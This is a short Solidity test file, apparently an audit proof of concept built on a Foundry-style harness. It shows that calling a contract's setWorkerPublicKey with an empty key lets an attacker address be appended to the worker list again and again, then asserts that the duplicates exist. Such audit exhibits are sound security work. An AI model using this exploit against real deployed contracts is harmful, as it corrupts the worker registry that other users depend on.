// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);

        // setWorkerPublicKey only pushes msg.sender when workersPublicKey[msg.sender].length == 0.
        // Passing an empty key keeps the stored length at 0, so every call re-appends the attacker.
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey("");
        blueprint.setWorkerPublicKey("");
        blueprint.setWorkerPublicKey("");
        vm.stopPrank();

        address[] memory workers = blueprint.getWorkerAddresses();
        uint256 count = 0;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) count++;
        }
        assertGt(count, 1, "worker list not inflated with duplicate attacker entries");
    }
}
